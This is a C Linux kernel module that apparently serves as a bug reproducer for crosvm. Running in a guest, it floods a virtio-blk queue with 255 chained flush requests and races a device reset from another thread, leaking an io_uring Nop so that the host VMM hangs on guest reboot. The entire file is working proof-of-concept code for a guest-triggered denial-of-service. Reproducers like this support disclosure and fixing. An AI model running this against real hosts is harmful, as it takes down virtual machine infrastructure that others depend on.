/*
 * Guest-side reproducer for crosvm UringReactor::wake() NoSpace Nop leak.
 *
 * Activates 1 virtio-blk queue and kicks 255 VIRTIO_BLK_T_FLUSH requests
 * chained to shared status descriptor desc[255], filling all 256 SQ slots
 * in a single worker PROCESSING tick (1 kick_evt + 255 fsyncs = 256 SQEs).
 * While io_uring_enter(256, 1, GETEVENTS) is blocked with added == 256 and
 * state == WAITING, a second vCPU writes 0 to device_status (BlockAsync::reset)
 * so UringReactor::wake() hits add_nop() -> NoSpace and leaks OpStatus::Nop.
 * On guest reboot, crosvm hangs forever in on_executor_drop().
 */

#include <linux/completion.h>
#include <linux/delay.h>
#include <linux/dma-mapping.h>
#include <linux/init.h>
#include <linux/io.h>
#include <linux/kernel.h>
#include <linux/kthread.h>
#include <linux/module.h>
#include <linux/pci.h>
#include <linux/slab.h>
#include <linux/virtio_blk.h>
#include <linux/virtio_config.h>
#include <linux/virtio_ids.h>
#include <linux/virtio_pci.h>
#include <linux/virtio_ring.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("crosvm UringReactor wake() NoSpace reproducer");
MODULE_DESCRIPTION("Guest reproducer for UringReactor::wake() leaked OpStatus::Nop");
MODULE_VERSION("1.0");

static unsigned int attempts = 40;
module_param(attempts, uint, 0644);
MODULE_PARM_DESC(attempts, "Trigger iterations before returning (default 40)");

#define VQ_SIZE 256
#define FLUSH_BURST 255

struct raw_vq {
	u16 idx;
	u16 size;
	u16 notify_off;
	u16 avail_idx;
	u16 last_used_idx;

	struct vring_desc *desc;
	dma_addr_t desc_dma;
	size_t desc_bytes;

	struct vring_avail *avail;
	dma_addr_t avail_dma;
	size_t avail_bytes;

	struct vring_used *used;
	dma_addr_t used_dma;
	size_t used_bytes;

	struct virtio_blk_outhdr *hdrs;
	dma_addr_t hdrs_dma;
	u8 *statuses;
	dma_addr_t statuses_dma;
	u8 *data_buf;
	dma_addr_t data_dma;
};

struct repro_dev {
	struct pci_dev *pdev;
	void __iomem *bars[6];
	struct virtio_pci_common_cfg __iomem *common;
	void __iomem *notify_base;
	u32 notify_off_mul;
	struct raw_vq vq;
};

struct reset_worker_args {
	struct repro_dev *rdev;
	struct completion go;
	struct completion done;
	unsigned int delay_us;
};

static int find_virtio_cap(struct pci_dev *pdev, u8 cfg_type,
			   u8 *bar, u32 *offset, u32 *length, u32 *extra)
{
	int pos = pci_find_capability(pdev, PCI_CAP_ID_VNDR);

	while (pos) {
		u8 type, cap_bar;
		u32 off, len;

		pci_read_config_byte(pdev, pos + offsetof(struct virtio_pci_cap, cfg_type), &type);
		if (type == cfg_type) {
			pci_read_config_byte(pdev, pos + offsetof(struct virtio_pci_cap, bar), &cap_bar);
			pci_read_config_dword(pdev, pos + offsetof(struct virtio_pci_cap, offset), &off);
			pci_read_config_dword(pdev, pos + offsetof(struct virtio_pci_cap, length), &len);
			if (extra && cfg_type == VIRTIO_PCI_CAP_NOTIFY_CFG) {
				pci_read_config_dword(
					pdev,
					pos + offsetof(struct virtio_pci_notify_cap, notify_off_multiplier),
					extra);
			}
			*bar = cap_bar;
			*offset = off;
			*length = len;
			return 0;
		}
		pci_read_config_byte(pdev, pos + PCI_CAP_LIST_NEXT, (u8 *)&pos);
	}
	return -ENOENT;
}

static void __iomem *map_bar(struct repro_dev *rdev, u8 bar)
{
	if (bar >= 6)
		return NULL;
	if (!rdev->bars[bar])
		rdev->bars[bar] = pci_iomap(rdev->pdev, bar, 0);
	return rdev->bars[bar];
}

static inline void vq_kick(struct repro_dev *rdev, struct raw_vq *vq)
{
	wmb();
	iowrite16(vq->idx, rdev->notify_base + (u64)vq->notify_off * rdev->notify_off_mul);
}

static void free_vq(struct repro_dev *rdev)
{
	struct device *dev = &rdev->pdev->dev;
	struct raw_vq *vq = &rdev->vq;

	if (vq->desc)
		dma_free_coherent(dev, vq->desc_bytes, vq->desc, vq->desc_dma);
	if (vq->avail)
		dma_free_coherent(dev, vq->avail_bytes, vq->avail, vq->avail_dma);
	if (vq->used)
		dma_free_coherent(dev, vq->used_bytes, vq->used, vq->used_dma);
	if (vq->hdrs)
		dma_free_coherent(dev, PAGE_SIZE * 2, vq->hdrs, vq->hdrs_dma);
	if (vq->statuses)
		dma_free_coherent(dev, PAGE_SIZE, vq->statuses, vq->statuses_dma);
	if (vq->data_buf)
		dma_free_coherent(dev, PAGE_SIZE, vq->data_buf, vq->data_dma);
	memset(vq, 0, sizeof(*vq));
}

static int setup_device(struct repro_dev *rdev)
{
	struct virtio_pci_common_cfg __iomem *c = rdev->common;
	struct device *dev = &rdev->pdev->dev;
	struct raw_vq *vq = &rdev->vq;
	u32 feat_lo, feat_hi;
	u16 qsz;

	iowrite8(0, &c->device_status);
	while (ioread8(&c->device_status) != 0)
		cpu_relax();

	iowrite8(VIRTIO_CONFIG_S_ACKNOWLEDGE, &c->device_status);
	iowrite8(VIRTIO_CONFIG_S_ACKNOWLEDGE | VIRTIO_CONFIG_S_DRIVER, &c->device_status);

	iowrite32(0, &c->device_feature_select);
	feat_lo = ioread32(&c->device_feature);
	iowrite32(1, &c->device_feature_select);
	feat_hi = ioread32(&c->device_feature);

	feat_lo &= (1U << VIRTIO_BLK_F_FLUSH);
	feat_hi &= (1U << (VIRTIO_F_VERSION_1 - 32));

	iowrite32(0, &c->guest_feature_select);
	iowrite32(feat_lo, &c->guest_feature);
	iowrite32(1, &c->guest_feature_select);
	iowrite32(feat_hi, &c->guest_feature);

	iowrite8(VIRTIO_CONFIG_S_ACKNOWLEDGE | VIRTIO_CONFIG_S_DRIVER |
		 VIRTIO_CONFIG_S_FEATURES_OK, &c->device_status);
	if (!(ioread8(&c->device_status) & VIRTIO_CONFIG_S_FEATURES_OK)) {
		pr_err("uring_wake_nop_leak: FEATURES_OK rejected\n");
		return -EIO;
	}

	iowrite16(0, &c->queue_select);
	qsz = ioread16(&c->queue_size);
	if (qsz > VQ_SIZE)
		qsz = VQ_SIZE;
	iowrite16(qsz, &c->queue_size);

	vq->idx = 0;
	vq->size = qsz;
	vq->notify_off = ioread16(&c->queue_notify_off);
	vq->avail_idx = 0;
	vq->last_used_idx = 0;

	vq->desc_bytes = PAGE_ALIGN(sizeof(struct vring_desc) * qsz);
	vq->avail_bytes = PAGE_ALIGN(sizeof(struct vring_avail) + sizeof(__virtio16) * qsz + 2);
	vq->used_bytes = PAGE_ALIGN(sizeof(struct vring_used) + sizeof(struct vring_used_elem) * qsz + 2);

	vq->desc = dma_alloc_coherent(dev, vq->desc_bytes, &vq->desc_dma, GFP_KERNEL);
	vq->avail = dma_alloc_coherent(dev, vq->avail_bytes, &vq->avail_dma, GFP_KERNEL);
	vq->used = dma_alloc_coherent(dev, vq->used_bytes, &vq->used_dma, GFP_KERNEL);
	vq->hdrs = dma_alloc_coherent(dev, PAGE_SIZE * 2, &vq->hdrs_dma, GFP_KERNEL);
	vq->statuses = dma_alloc_coherent(dev, PAGE_SIZE, &vq->statuses_dma, GFP_KERNEL);
	vq->data_buf = dma_alloc_coherent(dev, PAGE_SIZE, &vq->data_dma, GFP_KERNEL);
	if (!vq->desc || !vq->avail || !vq->used ||
	    !vq->hdrs || !vq->statuses || !vq->data_buf) {
		free_vq(rdev);
		return -ENOMEM;
	}

	iowrite32(lower_32_bits(vq->desc_dma), &c->queue_desc_lo);
	iowrite32(upper_32_bits(vq->desc_dma), &c->queue_desc_hi);
	iowrite32(lower_32_bits(vq->avail_dma), &c->queue_avail_lo);
	iowrite32(upper_32_bits(vq->avail_dma), &c->queue_avail_hi);
	iowrite32(lower_32_bits(vq->used_dma), &c->queue_used_lo);
	iowrite32(upper_32_bits(vq->used_dma), &c->queue_used_hi);
	iowrite16(1, &c->queue_enable);

	iowrite8(VIRTIO_CONFIG_S_ACKNOWLEDGE | VIRTIO_CONFIG_S_DRIVER |
		 VIRTIO_CONFIG_S_FEATURES_OK | VIRTIO_CONFIG_S_DRIVER_OK,
		 &c->device_status);
	return 0;
}

static void submit_dirty_write(struct repro_dev *rdev, u64 sector, u8 fill)
{
	struct raw_vq *vq = &rdev->vq;
	int tries = 0;

	memset(vq->data_buf, fill, PAGE_SIZE);
	vq->hdrs[0].type = cpu_to_le32(VIRTIO_BLK_T_OUT);
	vq->hdrs[0].ioprio = 0;
	vq->hdrs[0].sector = cpu_to_le64(sector);
	vq->statuses[0] = 0xff;

	vq->desc[0].addr = cpu_to_le64(vq->hdrs_dma);
	vq->desc[0].len = cpu_to_le32(sizeof(struct virtio_blk_outhdr));
	vq->desc[0].flags = cpu_to_le16(VRING_DESC_F_NEXT);
	vq->desc[0].next = cpu_to_le16(1);

	vq->desc[1].addr = cpu_to_le64(vq->data_dma);
	vq->desc[1].len = cpu_to_le32(PAGE_SIZE);
	vq->desc[1].flags = cpu_to_le16(VRING_DESC_F_NEXT);
	vq->desc[1].next = cpu_to_le16(2);

	vq->desc[2].addr = cpu_to_le64(vq->statuses_dma);
	vq->desc[2].len = cpu_to_le32(1);
	vq->desc[2].flags = cpu_to_le16(VRING_DESC_F_WRITE);
	vq->desc[2].next = 0;

	vq->avail->ring[vq->avail_idx % vq->size] = cpu_to_le16(0);
	wmb();
	vq->avail_idx++;
	vq->avail->idx = cpu_to_le16(vq->avail_idx);
	vq_kick(rdev, vq);

	while (le16_to_cpu(READ_ONCE(vq->used->idx)) == vq->last_used_idx && tries++ < 5000)
		udelay(100);
	vq->last_used_idx = le16_to_cpu(READ_ONCE(vq->used->idx));
}

static void stage_shared_status_flushes(struct raw_vq *vq, u16 count)
{
	const u16 status_desc = vq->size - 1;
	u16 i;

	vq->statuses[0] = 0xff;
	vq->desc[status_desc].addr = cpu_to_le64(vq->statuses_dma);
	vq->desc[status_desc].len = cpu_to_le32(1);
	vq->desc[status_desc].flags = cpu_to_le16(VRING_DESC_F_WRITE);
	vq->desc[status_desc].next = 0;

	for (i = 0; i < count; i++) {
		vq->hdrs[i].type = cpu_to_le32(VIRTIO_BLK_T_FLUSH);
		vq->hdrs[i].ioprio = 0;
		vq->hdrs[i].sector = 0;

		vq->desc[i].addr = cpu_to_le64(vq->hdrs_dma + i * sizeof(struct virtio_blk_outhdr));
		vq->desc[i].len = cpu_to_le32(sizeof(struct virtio_blk_outhdr));
		vq->desc[i].flags = cpu_to_le16(VRING_DESC_F_NEXT);
		vq->desc[i].next = cpu_to_le16(status_desc);

		vq->avail->ring[vq->avail_idx % vq->size] = cpu_to_le16(i);
		vq->avail_idx++;
	}
	wmb();
	vq->avail->idx = cpu_to_le16(vq->avail_idx);
}

static int reset_worker_fn(void *arg)
{
	struct reset_worker_args *a = arg;

	wait_for_completion(&a->go);
	if (a->delay_us)
		udelay(a->delay_us);
	iowrite8(0, &a->rdev->common->device_status);
	complete(&a->done);
	return 0;
}

static int run_repro(struct repro_dev *rdev)
{
	unsigned int iter;
	int ret;

	pr_info("uring_wake_nop_leak: running attempts=%u\n", attempts);
	for (iter = 0; iter < attempts; iter++) {
		struct reset_worker_args args;
		struct task_struct *kt;

		ret = setup_device(rdev);
		if (ret)
			return ret;

		submit_dirty_write(rdev, iter * 8, (u8)(iter + 1));
		stage_shared_status_flushes(&rdev->vq, FLUSH_BURST);

		args.rdev = rdev;
		init_completion(&args.go);
		init_completion(&args.done);
		args.delay_us = iter * 250;

		kt = kthread_run(reset_worker_fn, &args, "uring_wake_repro");
		if (IS_ERR(kt)) {
			free_vq(rdev);
			return PTR_ERR(kt);
		}

		vq_kick(rdev, &rdev->vq);
		complete(&args.go);
		wait_for_completion(&args.done);

		msleep(5);
		free_vq(rdev);
	}
	pr_info("uring_wake_nop_leak: finished %u iterations\n", attempts);
	return 0;
}

static int repro_probe(struct pci_dev *pdev, const struct pci_device_id *id)
{
	struct repro_dev *rdev;
	u8 common_bar, notify_bar;
	u32 common_off, common_len, notify_off, notify_len, notify_mul = 0;
	void __iomem *common_base, *notify_base;
	int ret, b;

	rdev = kzalloc(sizeof(*rdev), GFP_KERNEL);
	if (!rdev)
		return -ENOMEM;
	rdev->pdev = pdev;
	pci_set_drvdata(pdev, rdev);

	ret = pci_enable_device(pdev);
	if (ret)
		goto err_free;
	pci_set_master(pdev);
	ret = dma_set_mask_and_coherent(&pdev->dev, DMA_BIT_MASK(64));
	if (ret)
		goto err_disable;

	ret = find_virtio_cap(pdev, VIRTIO_PCI_CAP_COMMON_CFG,
			      &common_bar, &common_off, &common_len, NULL);
	if (ret)
		goto err_disable;
	ret = find_virtio_cap(pdev, VIRTIO_PCI_CAP_NOTIFY_CFG,
			      &notify_bar, &notify_off, &notify_len, &notify_mul);
	if (ret)
		goto err_disable;

	common_base = map_bar(rdev, common_bar);
	notify_base = map_bar(rdev, notify_bar);
	if (!common_base || !notify_base) {
		ret = -ENOMEM;
		goto err_unmap;
	}
	rdev->common = common_base + common_off;
	rdev->notify_base = notify_base + notify_off;
	rdev->notify_off_mul = notify_mul;

	ret = run_repro(rdev);

err_unmap:
	free_vq(rdev);
	for (b = 0; b < 6; b++) {
		if (rdev->bars[b])
			pci_iounmap(pdev, rdev->bars[b]);
	}
err_disable:
	pci_disable_device(pdev);
err_free:
	kfree(rdev);
	return ret ? ret : -ENODEV;
}

static void repro_remove(struct pci_dev *pdev)
{
}

static const struct pci_device_id repro_ids[] = {
	{ PCI_DEVICE(0x1af4, 0x1042) },
	{ PCI_DEVICE(0x1af4, 0x1001) },
	{ 0, }
};

static struct pci_driver repro_driver = {
	.name = "uring_wake_nop_leak",
	.id_table = repro_ids,
	.probe = repro_probe,
	.remove = repro_remove,
};

static int __init repro_init(void)
{
	return pci_register_driver(&repro_driver);
}

static void __exit repro_exit(void)
{
	pci_unregister_driver(&repro_driver);
}

module_init(repro_init);
module_exit(repro_exit);
